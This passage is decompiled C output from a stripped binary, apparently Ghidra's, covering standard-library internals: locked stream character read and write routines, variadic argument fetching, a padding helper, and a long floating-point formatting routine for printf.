    local_88 = param_1;
    local_78 = param_2;
    local_68 = param_3;
    local_58 = param_4;
    local_48 = param_5;
    local_38 = param_6;
    local_28 = param_7;
    local_18 = param_8;
  }
  local_c0 = *(long *)(in_FS_OFFSET + 0x28);
  local_d0 = &stack0x00000008;
  local_d8 = 0x10;
  local_c8 = local_b8;
  local_d4 = 0x30;
  local_a8 = param_11;
  local_a0 = param_12;
  local_98 = param_13;
  local_90 = param_14;
  FUN_0040c910(param_9,param_10,&local_d8);
  if (local_c0 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_004096d0 @ 004096d0 ----
uint FUN_004096d0(byte param_1,long param_2)

{
  uint uVar1;
  byte *pbVar2;
  int iVar3;
  uint uVar4;
  
  LOCK();
  iVar3 = *(int *)(param_2 + 0x8c);
  if (iVar3 == 0) {
    *(int *)(param_2 + 0x8c) = 0x3fffffff;
    iVar3 = 0;
  }
  UNLOCK();
  if (iVar3 != 0) {
    FUN_004108b0(param_2);
  }
  uVar4 = (uint)param_1;
  if ((*(uint *)(param_2 + 0x90) == uVar4) ||
     (pbVar2 = *(byte **)(param_2 + 0x28), pbVar2 == *(byte **)(param_2 + 0x20))) {
    uVar4 = FUN_004109c0(param_2,uVar4);
  }
  else {
    *(byte **)(param_2 + 0x28) = pbVar2 + 1;
    *pbVar2 = param_1;
  }
  LOCK();
  uVar1 = *(uint *)(param_2 + 0x8c);
  *(uint *)(param_2 + 0x8c) = 0;
  UNLOCK();
  if ((uVar1 & 0x40000000) != 0) {
    syscall();
  }
  return uVar4;
}

// ---- FUN_00409790 @ 00409790 ----

void FUN_00409790(uint param_1,long param_2)

{
  uint uVar1;
  undefined1 *puVar2;
  long *in_FS_OFFSET;
  
  uVar1 = *(uint *)(param_2 + 0x8c);
  if ((-1 < (int)uVar1) &&
     ((uVar1 == 0 || ((uVar1 & 0xbfffffff) != *(uint *)(*in_FS_OFFSET + 0x30))))) {
    FUN_004096d0(param_1,param_2);
    return;
  }
  if (((param_1 & 0xff) != *(uint *)(param_2 + 0x90)) &&
     (puVar2 = *(undefined1 **)(param_2 + 0x28), puVar2 != *(undefined1 **)(param_2 + 0x20))) {
    *(undefined1 **)(param_2 + 0x28) = puVar2 + 1;
    *puVar2 = (char)param_1;
    return;
  }
  FUN_004109c0(param_2,param_1 & 0xff);
  return;
}

// ---- FUN_00409800 @ 00409800 ----
uint FUN_00409800(long param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  byte *pbVar4;
  
  LOCK();
  iVar2 = *(int *)(param_1 + 0x8c);
  if (iVar2 == 0) {
    *(int *)(param_1 + 0x8c) = 0x3fffffff;
    iVar2 = 0;
  }
  UNLOCK();
  if (iVar2 == 0) {
    pbVar4 = *(byte **)(param_1 + 8);
    if (pbVar4 == *(byte **)(param_1 + 0x10)) {
LAB_0040988f:
      uVar3 = FUN_00410bf0();
      goto LAB_00409838;
    }
  }
  else {
    FUN_004108b0();
    pbVar4 = *(byte **)(param_1 + 8);
    if (pbVar4 == *(byte **)(param_1 + 0x10)) goto LAB_0040988f;
  }
  *(byte **)(param_1 + 8) = pbVar4 + 1;
  uVar3 = (uint)*pbVar4;
LAB_00409838:
  LOCK();
  uVar1 = *(uint *)(param_1 + 0x8c);
  *(uint *)(param_1 + 0x8c) = 0;
  UNLOCK();
  if ((uVar1 & 0x40000000) != 0) {
    syscall();
  }
  return uVar3;
}

// ---- FUN_004098d0 @ 004098d0 ----

ulong FUN_004098d0(long param_1)

{
  uint uVar1;
  byte *pbVar2;
  ulong uVar3;
  long *in_FS_OFFSET;
  
  uVar1 = *(uint *)(param_1 + 0x8c);
  if ((-1 < (int)uVar1) &&
     ((uVar1 == 0 || ((uVar1 & 0xbfffffff) != *(uint *)(*in_FS_OFFSET + 0x30))))) {
    uVar3 = FUN_00409800();
    return uVar3;
  }
  pbVar2 = *(byte **)(param_1 + 8);
  if (pbVar2 != *(byte **)(param_1 + 0x10)) {
    *(byte **)(param_1 + 8) = pbVar2 + 1;
    return (ulong)*pbVar2;
  }
  uVar3 = FUN_00410bf0();
  return uVar3;
}

// ---- FUN_00409930 @ 00409930 ----

void FUN_00409930(void)

{
  long lVar1;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0040cc10();
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_004099e0 @ 004099e0 ----

void FUN_004099e0(longdouble *param_1,undefined4 param_2,uint *param_3)

{
  uint uVar1;
  ulong *puVar2;
  longdouble *plVar3;
  ushort *puVar4;
  double *pdVar5;
  int *piVar6;
  uint *puVar7;
  byte *pbVar8;
  char *pcVar9;
  short *psVar10;
  
  switch(param_2) {
  case 9:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0x13:
  case 0x14:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
    break;
  case 10:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      piVar6 = (int *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      piVar6 = *(int **)(param_3 + 2);
      *(int **)(param_3 + 2) = piVar6 + 2;
    }
    *(long *)param_1 = (long)*piVar6;
    return;
  case 0xb:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar7 = (uint *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar7 = *(uint **)(param_3 + 2);
      *(uint **)(param_3 + 2) = puVar7 + 2;
    }
    *(ulong *)param_1 = (ulong)*puVar7;
    return;
  case 0xf:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      psVar10 = (short *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      psVar10 = *(short **)(param_3 + 2);
      *(short **)(param_3 + 2) = psVar10 + 4;
    }
    *(long *)param_1 = (long)*psVar10;
    return;
  case 0x10:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar4 = (ushort *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar4 = *(ushort **)(param_3 + 2);
      *(ushort **)(param_3 + 2) = puVar4 + 4;
    }
    *(ulong *)param_1 = (ulong)*puVar4;
    return;
  case 0x11:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      pcVar9 = (char *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      pcVar9 = *(char **)(param_3 + 2);
      *(char **)(param_3 + 2) = pcVar9 + 8;
    }
    *(long *)param_1 = (long)*pcVar9;
    return;
  case 0x12:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      pbVar8 = (byte *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      pbVar8 = *(byte **)(param_3 + 2);
      *(byte **)(param_3 + 2) = pbVar8 + 8;
    }
    *(ulong *)param_1 = (ulong)*pbVar8;
    return;
  case 0x19:
    uVar1 = param_3[1];
    if (uVar1 < 0xb0) {
      pdVar5 = (double *)((ulong)uVar1 + *(long *)(param_3 + 4));
      param_3[1] = uVar1 + 0x10;
    }
    else {
      pdVar5 = *(double **)(param_3 + 2);
      *(double **)(param_3 + 2) = pdVar5 + 1;
    }
    *param_1 = (longdouble)*pdVar5;
    return;
  case 0x1a:
    plVar3 = (longdouble *)(*(long *)(param_3 + 2) + 0xfU & 0xfffffffffffffff0);
    *(longdouble **)(param_3 + 2) = plVar3 + 1;
    *param_1 = *plVar3;
  default:
    return;
  }
  uVar1 = *param_3;
  if (0x2f < uVar1) {
    puVar2 = *(ulong **)(param_3 + 2);
    *(ulong **)(param_3 + 2) = puVar2 + 1;
    *(ulong *)param_1 = *puVar2;
    return;
  }
  *param_3 = uVar1 + 8;
  *(ulong *)param_1 = *(ulong *)((ulong)uVar1 + *(long *)(param_3 + 4));
  return;
}

// ---- FUN_00409be0 @ 00409be0 ----

void FUN_00409be0(uint *param_1,char param_2,int param_3,int param_4)

{
  uint uVar1;
  uint uVar2;
  long lVar3;
  uint uVar4;
  long in_FS_OFFSET;
  undefined1 local_138 [264];
  long local_30;
  
  uVar2 = param_3 - param_4;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  lVar3 = 0x100;
  if ((int)uVar2 < 0x101) {
    lVar3 = (long)(int)uVar2;
  }
  FUN_0040e277(local_138,(int)param_2,lVar3);
  if ((int)uVar2 < 0x100) {
    uVar1 = *param_1;
  }
  else {
    uVar1 = *param_1;
    uVar4 = uVar2;
    do {
      while ((uVar1 & 0x20) == 0) {
        uVar4 = uVar4 - 0x100;
        FUN_00410c60(local_138,0x100,param_1);
        uVar1 = *param_1;
        if (uVar4 < 0x100) goto LAB_00409c78;
      }
      uVar4 = uVar4 - 0x100;
    } while (0xff < uVar4);
LAB_00409c78:
    uVar2 = uVar2 & 0xff;
  }
  if ((uVar1 & 0x20) == 0) {
    FUN_00410c60(local_138,(long)(int)uVar2,param_1);
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_00409d00 @ 00409d00 ----
int FUN_00409d00(uint *param_1,ulong param_2,ulong param_3,uint param_4,uint param_5,
                undefined8 param_6,undefined8 param_7,undefined2 param_8)

{
  undefined1 (*pauVar1) [16];
  undefined1 (*pauVar2) [16];
  uint3 uVar3;
  char cVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  uint *puVar9;
  uint *puVar10;
  byte *pbVar11;
  uint *puVar12;
  char *pcVar13;
  undefined1 (*pauVar14) [16];
  byte *pbVar15;
  byte bVar16;
  char *pcVar17;
  uint uVar18;
  ulong uVar19;
  uint *puVar20;
  uint *puVar21;
  int iVar22;
  undefined7 uVar24;
  ulong uVar23;
  undefined1 (*pauVar25) [16];
  char *pcVar26;
  char *pcVar27;
  ulong uVar28;
  long lVar29;
  int iVar30;
  long lVar31;
  undefined *puVar32;
  byte *pbVar33;
  uint uVar34;
  uint uVar35;
  long in_FS_OFFSET;
  bool bVar36;
  longdouble in_ST0;
  longdouble lVar37;
  longdouble lVar38;
  undefined4 uVar39;
  undefined4 uVar41;
  undefined4 uVar42;
  undefined1 auVar40 [16];
  undefined4 uVar43;
  char *local_1d90;
  char *local_1d80;
  uint local_1d70;
  uint local_1d28 [1770];
  uint local_180 [69];
  char acStack_6b [11];
  char local_60 [32];
  long local_40;
  
  uVar23 = param_3 & 0xffffffff;
  iVar22 = (int)param_2;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar19 = param_2;
  iVar5 = FUN_0040ff80();
  if (iVar5 == 0) {
    if ((param_4 & 0x800) == 0) {
      local_1d80 = " 0X-0x+0x 0x";
      local_1d70 = param_4 & 1;
      if ((param_4 & 1) == 0) {
        local_1d80 = "0X+0X 0X-0x+0x 0x";
      }
    }
    else {
      local_1d70 = 1;
      local_1d80 = "+0X 0X-0x+0x 0x";
    }
  }
  else {
    lVar37 = (longdouble)CONCAT28(param_8,param_7);
    local_1d70 = 1;
    local_1d80 = "-0X+0X 0X-0x+0x 0x";
    param_7 = SUB108(-lVar37,0);
    param_8 = (undefined2)((unkuint10)-lVar37 >> 0x40);
  }
  iVar5 = FUN_0040ff10();
  uVar3 = (uint3)(param_4 >> 8);
  if (iVar5 < 2) {
    if ((param_5 & 0x20) == 0) {
      puVar32 = &DAT_00413361;
      if (!NAN((longdouble)CONCAT28(param_8,param_7))) {
        puVar32 = &DAT_00413359;
      }
    }
    else {
      puVar32 = &DAT_0041335d;
      if (!NAN((longdouble)CONCAT28(param_8,param_7))) {
        puVar32 = &DAT_00413365;
      }
    }
    iVar5 = local_1d70 + 3;
    if (((param_4 & 0x2000) == 0) && (iVar5 < iVar22)) {
      FUN_00409be0(param_1,0x20,param_2 & 0xffffffff,iVar5);
      bVar16 = (byte)*param_1;
    }
    else {
      bVar16 = (byte)*param_1;
    }
    if (((bVar16 & 0x20) == 0) &&
       (FUN_00410c60(local_1d80,local_1d70,param_1), (*param_1 & 0x20) == 0)) {
      FUN_00410c60(puVar32,3,param_1);
    }
    if ((((uVar3 ^ 0x20) & 0x120) == 0) && (iVar5 < iVar22)) {
LAB_0040a397:
      FUN_00409be0(param_1,0x20,iVar22,iVar5);
    }
LAB_0040a2d4:
    if (iVar22 <= iVar5) {
      iVar22 = iVar5;
    }
    goto LAB_0040a2df;
  }
  FUN_0040ffa0();
  in_ST0 = in_ST0 + in_ST0;
  iVar5 = 0;
  uVar34 = param_5 | 0x20;
  uVar24 = (undefined7)(uVar19 >> 8);
  uVar35 = (uint)param_3;
  if (in_ST0 != (longdouble)0) {
    if (uVar34 != 0x61) {
      if ((int)uVar35 < 0) {
        uVar35 = 1;
        uVar23 = 6;
      }
      else {
        uVar35 = (uint)CONCAT71(uVar24,uVar35 != 0);
      }
      iVar5 = -0x1d;
      in_ST0 = in_ST0 * (longdouble)_DAT_00413f14;
      goto LAB_00409e58;
    }
    iVar5 = -1;
LAB_0040a41b:
    pcVar17 = local_1d80 + 9;
    if ((param_5 & 0x20) == 0) {
      pcVar17 = local_1d80;
    }
    iVar30 = local_1d70 + 2;
    if (uVar35 < 0xf) {
      lVar37 = (longdouble)_DAT_00413f00;
      iVar7 = 0xe - uVar35;
      do {
        lVar37 = lVar37 * (longdouble)_DAT_00413f10;
        bVar36 = iVar7 != 0;
        iVar7 = iVar7 + -1;
      } while (bVar36);
      if (*pcVar17 == '-') {
        in_ST0 = -((-in_ST0 - lVar37) + lVar37);
      }
      else {
        in_ST0 = (in_ST0 + lVar37) - lVar37;
      }
    }
    if (iVar5 == 0) {
      acStack_6b[2] = 0x30;
      pcVar13 = acStack_6b + 2;
LAB_0040a4c0:
      cVar4 = '+';
    }
    else {
      iVar7 = -iVar5;
      if (0 < iVar5) {
        iVar7 = iVar5;
      }
      uVar23 = (long)iVar7;
      pcVar13 = acStack_6b + 3;
      do {
        pcVar26 = pcVar13;
        pcVar13 = pcVar26 + -1;
        *pcVar13 = (char)uVar23 + (char)(uVar23 / 10) * -10 + '0';
        bVar36 = 9 < uVar23;
        uVar23 = uVar23 / 10;
      } while (bVar36);
      if (pcVar13 == acStack_6b + 3) {
        acStack_6b[2] = 0x30;
        pcVar13 = pcVar26 + -2;
      }
      cVar4 = '-';
      if (-1 < iVar5) goto LAB_0040a4c0;
    }
    pbVar33 = (byte *)(acStack_6b + 3);
    pcVar13[-1] = cVar4;
    pcVar13[-2] = (byte)param_5 + 0xf;
    pbVar11 = pbVar33;
    do {
      pbVar15 = pbVar11 + 1;
      *pbVar11 = (&DAT_004140b0)[(int)ROUND(in_ST0)] | (byte)param_5 & 0x20;
      in_ST0 = (in_ST0 - (longdouble)(int)ROUND(in_ST0)) * (longdouble)_DAT_00413f10;
      if (pbVar11 == pbVar33) {
        if (((longdouble)0 == in_ST0) && ((int)uVar35 < 1)) {
          if ((param_4 & 8) != 0) {
            pbVar11[1] = 0x2e;
            pbVar15 = pbVar11 + 2;
          }
          break;
        }
        pbVar11[1] = 0x2e;
        pbVar15 = pbVar11 + 2;
      }
      pbVar11 = pbVar15;
    } while (in_ST0 != (longdouble)0);
    lVar31 = (long)pbVar33 - (long)(pcVar13 + -2);
    if ((long)(int)uVar35 <= (0x7ffffffd - lVar31) - (long)iVar30) {
      lVar29 = (long)pbVar15 - (long)pbVar33;
      iVar7 = (int)lVar29;
      iVar8 = iVar7;
      if ((uVar35 != 0) && (lVar29 + -1 <= (long)(int)uVar35)) {
        iVar8 = uVar35 + 2;
      }
      iVar8 = (int)lVar31 + iVar8;
      iVar7 = (int)lVar31 + iVar7;
      iVar5 = iVar30 + iVar8;
      if ((param_4 & 0x12000) == 0) {
        if (iVar22 <= iVar5) {
          if ((*param_1 & 0x20) == 0) goto LAB_0040a63e;
LAB_0040a32d:
          iVar8 = iVar8 - iVar7;
          if (iVar8 < 1) goto LAB_0040a2d4;
          bVar36 = iVar22 <= iVar5;
          goto LAB_0040a342;
        }
        FUN_00409be0(param_1,0x20,iVar22,iVar5);
        if ((*param_1 & 0x20) != 0) goto LAB_0040a32d;
LAB_0040a63e:
        FUN_00410c60(pcVar17,(long)iVar30,param_1);
        bVar36 = iVar22 <= iVar5;
        if ((((param_4 ^ 0x10000) & 0x12000) == 0) && (!bVar36)) {
LAB_0040a68a:
          FUN_00409be0(param_1,0x30,iVar22,iVar5);
          bVar36 = false;
        }
        if ((*param_1 & 0x20) != 0) goto LAB_0040b1cd;
        iVar8 = iVar8 - iVar7;
        FUN_00410c60(pbVar33,lVar29,param_1);
        if (0 < iVar8) goto LAB_0040a342;
LAB_0040a358:
        if ((*param_1 & 0x20) == 0) {
          FUN_00410c60(pcVar13 + -2,lVar31,param_1);
        }
      }
      else {
        if ((*param_1 & 0x20) == 0) goto LAB_0040a63e;
        bVar36 = iVar22 <= iVar5;
        if ((((param_4 ^ 0x10000) & 0x12000) == 0) && (!bVar36)) goto LAB_0040a68a;
LAB_0040b1cd:
        iVar8 = iVar8 - iVar7;
        if (0 < iVar8) {
LAB_0040a342:
          FUN_00409be0(param_1,0x30,iVar8,0);
          goto LAB_0040a358;
        }
      }
      if ((((uVar3 ^ 0x20) & 0x120) == 0) && (!bVar36)) goto LAB_0040a397;
      goto LAB_0040a2d4;
    }
    goto LAB_0040b5e7;
  }
  if (uVar34 == 0x61) goto LAB_0040a41b;
  if ((int)uVar35 < 0) {
    uVar35 = 1;
    uVar23 = 6;
  }
  else {
    uVar35 = (uint)CONCAT71(uVar24,uVar35 != 0);
  }
LAB_00409e58:
  puVar10 = local_1d28;
  puVar9 = local_1d28;
  if (-1 < iVar5) {
    puVar10 = local_180;
    puVar9 = local_180;
  }
  do {
    puVar21 = puVar10 + 1;
    *puVar10 = (uint)(long)ROUND(in_ST0);
    in_ST0 = (in_ST0 - (longdouble)((long)ROUND(in_ST0) & 0xffffffff)) * (longdouble)_DAT_00413f18;
    puVar10 = puVar21;
    puVar12 = puVar9;
  } while (in_ST0 != (longdouble)0);
  for (; 0 < iVar5; iVar5 = iVar5 - iVar30) {
    iVar30 = 0x1d;
    if (iVar5 < 0x1e) {
      iVar30 = iVar5;
    }
    if (puVar12 <= puVar21 + -1) {
      uVar19 = 0;
      puVar10 = puVar21 + -1;
      do {
        puVar20 = puVar10 + -1;
        uVar28 = ((ulong)*puVar10 << ((byte)iVar30 & 0x3f)) + uVar19;
        uVar19 = uVar28 / 1000000000;
        uVar18 = (uint)uVar19;
        uVar19 = uVar19 & 0xffffffff;
        *puVar10 = (int)uVar28 + uVar18 * -1000000000;
        puVar10 = puVar20;
      } while (puVar12 <= puVar20);
      if (uVar18 != 0) {
        puVar12[-1] = uVar18;
        puVar12 = puVar12 + -1;
      }
    }
    for (; (puVar12 < puVar21 && (puVar21[-1] == 0)); puVar21 = puVar21 + -1) {
    }
  }
  iVar30 = (int)uVar23;
  if (iVar5 != 0) {
    lVar31 = (ulong)(iVar30 + 0x1d) / 9 + 1;
    do {
      if (iVar5 < -9) {
        iVar5 = iVar5 + 9;
        bVar16 = 9;
        if (puVar21 <= puVar12) goto LAB_0040a701;
LAB_0040a02c:
        puVar10 = puVar12;
        uVar18 = 0;
        do {
          puVar20 = puVar10 + 1;
          uVar6 = (*puVar10 & (1 << (bVar16 & 0x1f)) - 1U) * (1000000000 >> (bVar16 & 0x1f));
          *puVar10 = (*puVar10 >> (bVar16 & 0x1f)) + uVar18;
          puVar10 = puVar20;
          uVar18 = uVar6;
        } while (puVar20 < puVar21);
        puVar10 = puVar12 + 1;
        if (*puVar12 != 0) {
          puVar10 = puVar12;
        }
        if (uVar6 != 0) {
          *puVar21 = uVar6;
          puVar21 = puVar21 + 1;
        }
LAB_0040a0c1:
        puVar12 = puVar10;
        if (uVar34 == 0x66) {
LAB_0040a720:
          puVar10 = puVar9;
        }
        if (lVar31 < (long)puVar21 - (long)puVar10 >> 2) {
          puVar21 = puVar10 + lVar31;
        }
      }
      else {
        bVar16 = -(char)iVar5;
        iVar5 = 0;
        if (puVar12 < puVar21) goto LAB_0040a02c;
LAB_0040a701:
        if (*puVar12 == 0) {
          puVar10 = puVar12 + 1;
          goto LAB_0040a0c1;
        }
        if (uVar34 == 0x66) goto LAB_0040a720;
      }
    } while (iVar5 != 0);
  }
  if (puVar12 < puVar21) {
    iVar5 = (int)((long)puVar9 - (long)puVar12 >> 2) * 9;
    uVar18 = 10;
    if (9 < *puVar12) {
      do {
        iVar5 = iVar5 + 1;
        uVar18 = uVar18 * 10;
      } while (uVar18 <= *puVar12);
    }
    iVar7 = 0;
    if (uVar34 != 0x66) {
      iVar7 = iVar5;
    }
    iVar7 = iVar30 - iVar7;
  }
  else {
    iVar5 = 0;
    iVar7 = iVar30;
  }
  iVar7 = iVar7 - (uVar34 == 0x67 & uVar35);
  if ((long)iVar7 < ((long)puVar21 - (long)puVar9 >> 2) * 9 + -9) {
    iVar7 = iVar7 + 0x24000;
    puVar10 = puVar9 + (long)(iVar7 / 9) + -0x3fff;
    iVar7 = iVar7 % 9;
    iVar8 = iVar7 + 1;
    if (iVar7 == 8) {
      uVar35 = 10;
    }
    else {
      uVar35 = 10;
      do {
        iVar8 = iVar8 + 1;
        uVar35 = uVar35 * 10;
      } while (iVar8 != 9);
    }
    uVar18 = *puVar10;
    uVar6 = uVar18 % uVar35;
    lVar37 = _DAT_00414290;
    if (uVar6 == 0) {
      puVar20 = puVar21;
      if (puVar21 != puVar10 + 1) {
        if ((((ulong)uVar18 / (ulong)uVar35 & 1) != 0) ||
           (((uVar35 == 1000000000 && (puVar12 < puVar10)) && ((puVar10[-1] & 1) != 0))))
        goto LAB_0040b24a;
        lVar37 = (longdouble)_DAT_00413f04;
        lVar38 = (longdouble)_DAT_00413f08;
        goto LAB_0040a753;
      }
    }
    else {
      if ((((ulong)uVar18 / (ulong)uVar35 & 1) == 0) &&
         (((uVar35 != 1000000000 || (puVar10 <= puVar12)) || ((puVar10[-1] & 1) == 0)))) {
        lVar37 = (longdouble)_DAT_00413f04;
      }
      if (uVar6 < (uint)((int)uVar35 >> 1)) {
LAB_0040b24a:
        lVar38 = (longdouble)_DAT_00413f08;
      }
      else if (((int)uVar35 >> 1 == uVar6) && (puVar21 == puVar10 + 1)) {
        lVar38 = (longdouble)1;
      }
      else {
        lVar38 = (longdouble)_DAT_00413f0c;
      }
LAB_0040a753:
      if ((local_1d70 != 0) && (*local_1d80 == '-')) {
        lVar37 = -lVar37;
        lVar38 = -lVar38;
      }
      if (lVar38 + lVar37 == lVar37) {
        *puVar10 = uVar18 - uVar6;
        puVar20 = puVar10 + 1;
      }
      else {
        uVar35 = (uVar18 - uVar6) + uVar35;
        *puVar10 = uVar35;
        if (uVar35 < 1000000000) {
          puVar20 = puVar10 + 1;
        }
        else {
          do {
            puVar20 = puVar10;
            puVar10 = puVar20 + -1;
            *puVar20 = 0;
            if (puVar10 < puVar12) {
              puVar12[-1] = 0;
              puVar12 = puVar12 + -1;
            }
            uVar35 = *puVar10;
            *puVar10 = uVar35 + 1;
          } while (999999999 < uVar35 + 1);
        }
        iVar5 = (int)((long)puVar9 - (long)puVar12 >> 2) * 9;
        if (9 < *puVar12) {
          uVar35 = 10;
          do {
            iVar5 = iVar5 + 1;
            uVar35 = uVar35 * 10;
          } while (uVar35 <= *puVar12);
        }
      }
    }
    if (puVar20 < puVar21) {
      puVar21 = puVar20;
    }
  }
  for (; (puVar12 < puVar21 && (puVar21[-1] == 0)); puVar21 = puVar21 + -1) {
  }
  if (uVar34 == 0x67) {
    iVar7 = 1;
    if (0 < iVar30) {
      iVar7 = iVar30;
    }
    if ((iVar5 < iVar7) && (-5 < iVar5)) {
      param_5 = param_5 - 1;
      uVar34 = iVar7 - (iVar5 + 1);
      uVar23 = (ulong)uVar34;
      if ((param_4 & 8) != 0) {
        if (uVar34 != 0) goto LAB_0040ac7d;
        iVar30 = 0x7ffffffd;
        iVar7 = 2;
        uVar34 = param_5 | 0x20;
        if (uVar34 != 0x66) goto LAB_0040a7e9;
        if (iVar5 == 0x7ffffffe) goto LAB_0040b5e7;
        if (iVar5 != 0) goto LAB_0040acc3;
        goto LAB_0040a8d9;
      }
      lVar31 = 9;
      if ((puVar12 < puVar21) && (uVar35 = puVar21[-1], uVar35 != 0)) {
        if ((uVar35 * -0x33333333 >> 1 | (uint)((uVar35 * -0x33333333 & 1) != 0) << 0x1f) <
            0x1999999a) {
LAB_0040b222:
          iVar30 = 0;
          uVar18 = 10;
          do {
            iVar30 = iVar30 + 1;
            uVar18 = uVar18 * 10;
          } while (uVar35 % uVar18 == 0);
          lVar31 = (long)iVar30;
        }
        else {
          lVar31 = 0;
        }
      }
      if ((param_5 | 0x20) != 0x66) goto LAB_0040b305;
      uVar23 = (((long)puVar21 - (long)puVar9 >> 2) * 9 + -9) - lVar31;
      if ((long)uVar23 < 0) {
        uVar23 = 0;
      }
      if ((long)(int)uVar34 < (long)uVar23) {
        uVar23 = (long)(int)uVar34;
      }
      uVar34 = 0x66;
      if (uVar23 == 0) {
LAB_0040b5f1:
        if (iVar5 != 0x7fffffff) {
          uVar23 = 0;
          iVar7 = 1;
          goto joined_r0x0040b604;
        }
        goto LAB_0040b5e7;
      }
      if (0x7ffffffd < (long)uVar23) goto LAB_0040b5e7;
      iVar7 = (int)uVar23 + 2;
      uVar23 = uVar23 & 0xffffffff;
      iVar30 = 0x7fffffff - iVar7;
LAB_0040acac:
      if (iVar5 <= iVar30) {
        uVar34 = 0x66;
        if (0 < iVar5) goto LAB_0040acc3;
        goto LAB_0040a8c5;
      }
    }
    else {
      param_5 = param_5 - 2;
      uVar34 = iVar7 - 1;
      uVar23 = (ulong)uVar34;
      if ((param_4 & 8) == 0) {
        if ((puVar12 < puVar21) && (uVar35 = puVar21[-1], uVar35 != 0)) {
          lVar31 = 0;
          if ((uVar35 * -0x33333333 >> 1 | (uint)((uVar35 * -0x33333333 & 1) != 0) << 0x1f) <
              0x1999999a) goto LAB_0040b222;
        }
        else {
          lVar31 = 9;
        }
LAB_0040b305:
        uVar19 = (((long)puVar21 - (long)puVar9 >> 2) * 9 + -9 + (long)iVar5) - lVar31;
        if ((long)uVar19 < 0) {
          uVar19 = 0;
        }
        if ((long)(int)uVar34 < (long)uVar19) {
          uVar19 = (long)(int)uVar34;
        }
        uVar23 = uVar19 & 0xffffffff;
        if (uVar19 == 0) {
          uVar34 = param_5 | 0x20;
          if (uVar34 == 0x66) goto LAB_0040b5f1;
          iVar30 = 0x7ffffffe;
          iVar7 = 1;
          uVar23 = 0;
          goto LAB_0040a7e9;
        }
        goto LAB_0040ac7d;
      }
      if (uVar34 == 0) {
        lVar31 = 0x7ffffffd;
        iVar7 = 2;
        uVar34 = param_5 | 0x20;
        goto LAB_0040a7f4;
      }
      if (uVar34 != 0x7ffffffe) {
        iVar7 = iVar7 + 1;
        uVar34 = param_5 | 0x20;
        lVar31 = (long)(0x7fffffff - iVar7);
        goto LAB_0040a7f4;
      }
    }
  }
  else {
    if (iVar30 == 0) {
      iVar7 = (param_4 >> 3 & 1) + 1;
      iVar30 = 0x7fffffff - iVar7;
      if (uVar34 != 0x66) goto LAB_0040a7e9;
      if (iVar30 < iVar5) goto LAB_0040b5e7;
joined_r0x0040b604:
      if (iVar5 < 1) goto LAB_0040a8d9;
LAB_0040acc3:
      iVar7 = iVar7 + iVar5;
      uVar34 = 0x66;
    }
    else {
LAB_0040ac7d:
      if (0x7ffffffd < (int)uVar23) goto LAB_0040b5e7;
      iVar7 = (int)uVar23 + 2;
      iVar30 = 0x7fffffff - iVar7;
      uVar34 = param_5 | 0x20;
      if (uVar34 == 0x66) goto LAB_0040acac;
LAB_0040a7e9:
      lVar31 = (long)iVar30;
      if (iVar5 != 0) {
LAB_0040a7f4:
        cVar4 = (char)param_5;
        iVar30 = -iVar5;
        if (0 < iVar5) {
          iVar30 = iVar5;
        }
        pcVar17 = acStack_6b + 3;
        uVar19 = (long)iVar30;
        do {
          pcVar17 = pcVar17 + -1;
          *pcVar17 = (char)uVar19 + (char)(uVar19 / 10) * -10 + '0';
          bVar36 = 9 < uVar19;
          uVar19 = uVar19 / 10;
        } while (bVar36);
        pcVar13 = acStack_6b + 3 + -(long)pcVar17;
        goto joined_r0x0040a873;
      }
      pcVar17 = acStack_6b + 3;
      do {
        cVar4 = (char)param_5;
        pcVar17 = pcVar17 + -1;
        *pcVar17 = '0';
        pcVar13 = acStack_6b + (3 - (long)pcVar17);
joined_r0x0040a873:
      } while ((long)pcVar13 < 2);
      local_1d90 = pcVar17 + -2;
      pcVar17[-1] = ((byte)(iVar5 >> 0x1f) & 2) + 0x2b;
      pcVar17[-2] = cVar4;
      if (lVar31 < (long)(acStack_6b + (3 - (long)local_1d90))) goto LAB_0040b5e7;
      iVar7 = iVar7 + (int)(acStack_6b + (3 - (long)local_1d90));
    }
LAB_0040a8c5:
    if (iVar7 <= (int)(0x7fffffff - local_1d70)) {
LAB_0040a8d9:
      uVar35 = (uint)uVar23;
      iVar7 = local_1d70 + iVar7;
      if ((param_4 & 0x12000) == 0) {
        if (iVar7 < iVar22) {
          FUN_00409be0(param_1,0x20,iVar22,iVar7);
          bVar16 = (byte)*param_1;
        }
        else {
          bVar16 = (byte)*param_1;
        }
        if ((bVar16 & 0x20) == 0) {
LAB_0040afe3:
          FUN_00410c60(local_1d80,local_1d70,param_1);
          goto LAB_0040affd;
        }
      }
      else {
        if ((*param_1 & 0x20) == 0) goto LAB_0040afe3;
LAB_0040affd:
        if ((((param_4 ^ 0x10000) & 0x12000) == 0) && (iVar7 < iVar22)) {
          FUN_00409be0(param_1,0x30,iVar22,iVar7);
